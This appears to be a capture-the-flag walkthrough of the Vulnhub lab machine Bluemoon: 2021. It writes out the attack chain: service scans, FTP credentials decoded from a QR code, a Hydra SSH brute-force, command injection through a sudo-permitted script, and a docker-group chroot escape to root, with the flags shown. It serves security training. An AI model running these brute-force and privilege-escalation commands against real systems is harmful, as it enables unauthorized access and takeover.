
# Bluemoon: 2021 — Vulnhub Machine Walkthrough

A full penetration-testing walkthrough of the **Bluemoon: 2021** boot2root machine from Vulnhub, covering reconnaissance, web enumeration, credential extraction, FTP access, SSH brute-forcing, and privilege escalation to root via a Docker misconfiguration.

- **Machine:** Bluemoon: 2021
- **Platform:** Vulnhub
- **Attacker OS:** Kali Linux
- **Goal:** Capture `user1.txt`, `user2.txt`, and `root.txt`

---

## Introduction

This repository documents a complete penetration-testing walkthrough of **Bluemoon: 2021**, a boot2root vulnerable virtual machine hosted on Vulnhub. The objective of the lab is to gain initial foothold, escalate privileges across local user accounts, and ultimately obtain root access by capturing three flags (`user1.txt`, `user2.txt`, and `root.txt`).

Throughout this exercise, the attack chain progresses through several realistic security weaknesses:

- **Reconnaissance & Service Enumeration:** Identifying the target host on the lab network and enumerating active services (`FTP`, `SSH`, and `HTTP`).
- **Web Enumeration & Hidden Credential Discovery:** Uncovering a hidden directory, following a maintenance redirect to a QR code image, and decoding it to extract FTP credentials.
- **FTP File Retrieval:** Accessing the FTP service to retrieve a hint file and a custom password list targeting a local user (`robin`).
- **SSH Brute-Forcing & Initial Access:** Using `hydra` with the targeted wordlist to authenticate via SSH as `robin` and capture the first user flag.
- **Machine:** Bluemoon: 2021
- **Platform:** Vulnhub
- **Attacker OS:** Kali Linux
- **Goal:** Capture `user1.txt`, `user2.txt`, and `root.txt`

---

## Table of Contents

1. [Phase 1: Reconnaissance and Port Scanning](#phase-1-reconnaissance-and-port-scanning)
2. [Phase 2: Web Enumeration and Credential Extraction](#phase-2-web-enumeration-and-credential-extraction)
3. [Phase 3: FTP Exploitation and File Retrieval](#phase-3-ftp-exploitation-and-file-retrieval)
4. [Phase 4: SSH Brute-Force and Initial Access (robin)](#phase-4-ssh-brute-force-and-initial-access-robin)
5. [Phase 5: Lateral Movement and Privilege Escalation (robin → jerry → root)](#phase-5-lateral-movement-and-privilege-escalation-robin--jerry--root)
6. [Summary of Flags](#summary-of-flags)
7. [Key Takeaways](#key-takeaways)

---

## Phase 1: Reconnaissance and Port Scanning

### Step 1 — Identify attacker IP

```bash
ifconfig
```

**What is the output?**
`ifconfig` lists the network interfaces on the attacking Kali machine. The relevant interface (`eth0`) shows our IP address on the lab network, `172.20.10.4`, which confirms we are on the same subnet as the target before scanning.

### Step 2 — Discover the target with a ping sweep

```bash
nmap -sn 172.20.10.0/24
```

**What is the output?**
A `-sn` scan is a "ping scan" — it skips port scanning and only checks which hosts on the `/24` subnet are alive, by sending ICMP/ARP probes. The scan returned four live hosts, including `172.20.10.5`, which stood out as the likely target (the others resolve to the gateway and other lab infrastructure).

| Host | Status |
|---|---|
| 172.20.10.1 | Up (gateway/router) |
| 172.20.10.3 | Up |
| 172.20.10.4 | Up (attacker/Kali) |
| 172.20.10.5 | Up (**target**) |

![ifconfig output and nmap ping sweep results](Screenshots/ss1.png)

### Step 3 — Full service/version scan on the target

```bash
nmap -sV -p- 172.20.10.5
```

**What is the output?**
`-sV` probes open ports to fingerprint the service and version running on each, and `-p-` scans all 65535 TCP ports rather than just the default top 1000. This is slower but thorough, and it revealed three open ports:

| Port | State | Service | Version |
|---|---|---|---|
| 21/tcp | open | ftp | vsftpd 3.0.3 |
| 22/tcp | open | ssh | OpenSSH 7.9p1 Debian 10+deb10u2 |
| 80/tcp | open | http | Apache httpd 2.4.38 (Debian) |

**Difference vs. a default `nmap <target>` scan:** a bare `nmap <target>` only checks the 1000 most common ports and does not run service/version detection, so it would show port numbers and generic guessed service names (e.g. `http`) without version strings. Adding `-sV` sends extra probes to each open port to confirm the actual software and version, at the cost of scan time; `-p-` further guarantees no non-standard port is missed.

![nmap service/version scan results](Screenshots/ss2.png)

This gives us three attack surfaces to investigate: an FTP server, an SSH server (need credentials), and a web server on port 80.

---

## Phase 2: Web Enumeration and Credential Extraction

### Step 1 — Browse to the web server

```
http://172.20.10.5
```

The landing page displayed the message **"-- Welcome --"** and **"The Game Begins"**, a themed index page with no obvious links — a strong hint that content is hidden and needs to be discovered rather than browsed to directly.

### Step 2 — Directory discovery

Manually (or via a directory brute-forcer such as `gobuster`/`dirb`), a directory named **`hidden_text`** was found:

```
http://172.20.10.5/hidden_text
```

This page displayed a "Maintenance!" notice with a **"Thank You"** link.

![Website landing page and the hidden_text maintenance page](Screenshots/ss3.png)

### Step 3 — Follow the link to a QR code

Clicking **Thank You** revealed an image containing a **QR code**. The image was downloaded to the local attacking machine.

![QR code found behind the Thank You link](Screenshots/ss4.png)

### Step 4 — Decode the QR code

The QR code image was uploaded to an online decoder:

```
https://zxing.org/w/decode.jspx
```

**What is the output?**
The decoder returned the barcode's raw text, which turned out to be an embedded shell script revealing FTP credentials:

```bash
#!/bin/bash

HOST=ip
USER=userftp
PASSWORD=ftpp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

![QR code decoded to reveal FTP credentials](Screenshots/ss5.png)

This is a classic steganography-style CTF technique: credentials are hidden inside an image (via a QR code) rather than placed in plaintext on the page, requiring the attacker to actually enumerate and decode content instead of just reading the HTML.

**Credentials obtained:**
- **Username:** `userftp`
- **Password:** `ftpp@ssword`

---

## Phase 3: FTP Exploitation and File Retrieval

### Step 1 — Connect to FTP with the extracted credentials

```bash
ftp 172.20.10.5
```

When prompted, the username `userftp` and password `ftpp@ssword` were supplied, and the login succeeded.

### Step 2 — List and download files

```bash
ls
get information.txt
get p_lists.txt
```

**What is the output?**
Two files were present in the FTP home directory:

| File | Size |
|---|---|
| `information.txt` | 147 bytes |
| `p_lists.txt` | 363 bytes |

Both were downloaded locally using the `get` command.

![FTP session - login, ls, and get commands](Screenshots/ss6.png)

### Step 3 — Read the retrieved files

```bash
cat information.txt
cat p_lists.txt
```

`information.txt` contained a taunting hint addressed to a user named **robin**:

```
Hello robin ... !

I'm Already Told You About Your Password Weakness.
I will give a Password list, you May Choose Anyone of The Password.
```

`p_lists.txt` contained a list of candidate passwords (e.g. `h4ck3rp455wd`, `4dm1n`, `Pr0h4ck3r`, `K4rv3ndh4nh4ck3r`, etc.) — in other words, a **custom wordlist** built specifically to brute-force the password for the user `robin` over SSH.

![Contents of information.txt and p_lists.txt](Screenshots/ss7.png)

**Why this matters:** the attacker now has a known username (`robin`, hinted at directly in the file) and a small, targeted wordlist — far more efficient than brute-forcing with a generic dictionary like `rockyou.txt`.

---

## Phase 4: SSH Brute-Force and Initial Access (robin)

### Step 1 — Brute-force SSH with Hydra

```bash
hydra -l robin -P p_lists.txt ssh://172.20.10.5
```

**What is the output?**
Hydra tries every password in `p_lists.txt` against the SSH service for the user `robin`. It successfully found a valid password:

```
[22][ssh] host: 172.20.10.5   login: robin   password: k4rv3ndh4nh4ck3r
```

![Hydra successfully cracks robin's SSH password](Screenshots/ss8.png)

### Step 2 — SSH in as robin

```bash
ssh robin@172.20.10.5
```

After accepting the host key and entering the cracked password, an interactive shell as `robin` was obtained.

### Step 3 — Capture Flag 1

```bash
ls -al
cat user1.txt
```

**What is the output?**
`ls -al` reveals robin's home directory contents, including `user1.txt` and a `project/` folder. Reading the flag:

```
You Gained User-1 Flag

  ⟹ Fl4g{u5er1r34ch3d5ucc355fully}
```

![SSH login as robin, directory listing, and User-1 flag](Screenshots/ss9.png)

### Step 4 — Enumerate sudo privileges

```bash
sudo -l
```

This showed that `robin` is permitted to run `/home/robin/project/feedback.sh` **as the user `jerry`** via `sudo`, without needing jerry's password — a clear privilege-escalation path.

```bash
cd project
ls
cat feedback.sh
```

Reading `feedback.sh` confirmed it asks for a name and "feedback" as input, then likely executes or logs that input without proper sanitization — a candidate for **command injection**.

---

## Phase 5: Lateral Movement and Privilege Escalation (robin → jerry → root)

### Step 1 — Exploit `feedback.sh` to pivot to jerry

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

When prompted:

```
Enter Your Name : jerry
Enter You FeedBack About This Target Machine : /bin/bash
```

**What happened?**
By supplying `/bin/bash` as the "feedback" input, the script executed it as a command rather than treating it as plain text — classic **command injection** — spawning an interactive shell running as `jerry` (since the script itself was invoked via `sudo -u jerry`).

### Step 2 — Capture Flag 2

```bash
whoami        # jerry
pwd
cd /home/jerry
ls
cat user2.txt
```

**Output:**

```
You Found User-2 Flag

  ⟹ Fl4g{Y0ur34ch3du53r25uc355ful1y}

You Are Reached Near To Me ... Try To Find
        - Root
```

![feedback.sh exploited to pivot to user jerry, capturing the User-2 flag](Screenshots/ss10.png)

### Step 3 — Upgrade to a full interactive shell

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

This spawns a proper TTY-backed bash shell, which supports tab completion, job control, and arrow-key history — useful for further interactive exploitation.

### Step 4 — Enumerate jerry's group memberships

```bash
id
```

**Output:**

```
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

Jerry belongs to the **`docker` group** — a well-known privilege-escalation vector, since any member of this group can run containers with root-equivalent access to the host filesystem.

### Step 5 — Abuse Docker to mount the host filesystem as root

```bash
docker image ls
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

**What is happening?**
- `docker image ls` confirms a usable local image (`alpine:latest`) is available.
- `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` mounts the **entire host root filesystem (`/`)** into the container at `/mnt`, then `chroot`s into it. Because Docker containers run as root by default (and the Docker daemon itself runs as root), this spawns a shell that is **root on the actual host**, not just inside the container.

```bash
id
```

```
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),...,27(sudo)
```

### Step 6 — Capture the Root Flag

```bash
cd /root
ls -al
cat root.txt
```

**Output:**

```
Congratulations ⟸

You Reached Root ... !

Root-Flag
    Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}

Created By
    Kirthik - Karvendhan
instagram = ___kirthik___

!......Bye See You Again......!
```

![id, docker image ls, docker chroot escape to root, and the Root flag](Screenshots/ss11.png)

---

## Summary of Flags

| Flag | Value | Obtained Via |
|---|---|---|
| User 1 | `Fl4g{u5er1r34ch3d5ucc355fully}` | SSH as `robin` (Hydra brute-force with custom wordlist) |
| User 2 | `Fl4g{Y0ur34ch3du53r25uc355ful1y}` | Command injection in `feedback.sh` via `sudo -u jerry` |
| Root | `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}` | Docker group privilege escalation (`docker` → root chroot) |

## Key Takeaways

- **Hidden content & steganography:** Sensitive credentials were hidden in a QR code embedded in an image rather than placed directly on the page — enumeration tools and manual browsing of "dead ends" (like a maintenance page) were essential.
- **Credential reuse / targeted wordlists:** Having a username (`robin`) and a purpose-built password list made SSH brute-forcing with Hydra fast and reliable, compared to a generic dictionary attack.
- **Insecure `sudo` delegation:** Allowing `robin` to run `feedback.sh` as `jerry` without input sanitization enabled arbitrary command execution — a reminder that any script invoked via `sudo` must rigorously validate user input.
- **Docker group = root:** Membership in the `docker` group is effectively equivalent to root access on the host, because containers can mount and `chroot` into the host filesystem. This group should never be granted to low-privilege or semi-trusted accounts.

---

### Tools Used

- `nmap` — host discovery and service/version scanning
- Web browser + manual directory enumeration — web recon
- `zxing.org` QR decoder — steganography/credential extraction
- `ftp` — file retrieval
- `hydra` — SSH password brute-forcing
- `ssh` — remote shell access
- `python3` (`pty.spawn`) — shell stabilization
- `docker` — privilege escalation via group misconfiguration

---


